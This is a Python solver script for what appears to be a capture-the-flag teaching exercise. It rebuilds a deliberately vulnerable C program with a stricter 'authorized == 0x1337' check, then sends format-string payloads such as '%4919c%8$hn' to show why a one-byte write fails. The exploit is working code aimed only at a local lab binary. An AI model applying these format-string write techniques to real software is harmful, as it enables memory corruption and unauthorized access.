#!/usr/bin/env python3
"""The exercise at the bottom of casefiles/pwn02_format_string.md, run for you.

    python3 solvers/pwn02_exercise.py

The target is rebuilt with a picky check, `authorized == 0x1337`, so a nonzero
byte is no longer enough. 0x1337 is 4919. Two things have to change and only
one of them is obvious: the count the recipe prints, and the width of the
write. `%hhn` writes one byte, so it writes 0x37 and the check fails with a
clean exit and no crash to tell you why.

This file is not one of verify.py's cases. Adding it changes no count.

Needs gcc in the path and nothing else.
"""

import os
import shutil
import struct
import subprocess
import sys
import tempfile

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from pwn01 import sym_addr

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SRC = os.path.join(ROOT, "pwn02", "vuln.c")
WANT = 0x1337


def main():
    work = tempfile.mkdtemp(prefix="pwn02ex-")
    src = os.path.join(work, "vuln.c")
    with open(SRC) as f:
        text = f.read()
    patched = text.replace("if (authorized)", "if (authorized == 0x%x)" % WANT)
    if patched == text:
        sys.exit("could not find the check in pwn02/vuln.c to patch")
    with open(src, "w") as f:
        f.write(patched)
    with open(os.path.join(work, "flag.txt"), "w") as f:
        f.write("pwn{the_write_was_wide_enough}\n")
    bin_path = os.path.join(work, "vuln")
    subprocess.run(
        ["gcc", "-fno-stack-protector", "-no-pie", "-O0", "-o", bin_path, src],
        check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )

    auth = sym_addr(bin_path, "authorized")
    addr = struct.pack("<Q", auth)
    print("  target rebuilt with `if (authorized == 0x%x)`" % WANT)
    print("  authorized at 0x%x, read from the ELF symbol table" % auth)
    print("  the count the recipe has to print is %d: 0x%x" % (WANT, WANT))
    print("")
    print("  %-18s %-10s %-9s %-6s %s"
          % ("recipe", "recipe len", "padding", "payload", "flag printed"))

    for recipe in (b"%4919c%8$hhn", b"%4919c%8$hn", b"%4919c%8$n",
                   b"%7$4919c%8$n"):
        payload = recipe.ljust(16, b".") + addr + b"\n"
        p = subprocess.run([bin_path], input=payload, capture_output=True, cwd=work)
        printed = b"flag:" in p.stdout
        print("  %-18s %-10d %-9d %-6d %s   (address at byte %d)"
              % (recipe.decode(), len(recipe), 16 - len(recipe), len(payload),
                 "yes" if printed else "no", payload.find(addr)))

    print("")
    print("  the one-byte write is not wrong about the slot, it is wrong about the")
    print("  width: it writes 0x37 into one byte and the check wants 0x1337.")
    shutil.rmtree(work, ignore_errors=True)


if __name__ == "__main__":
    main()
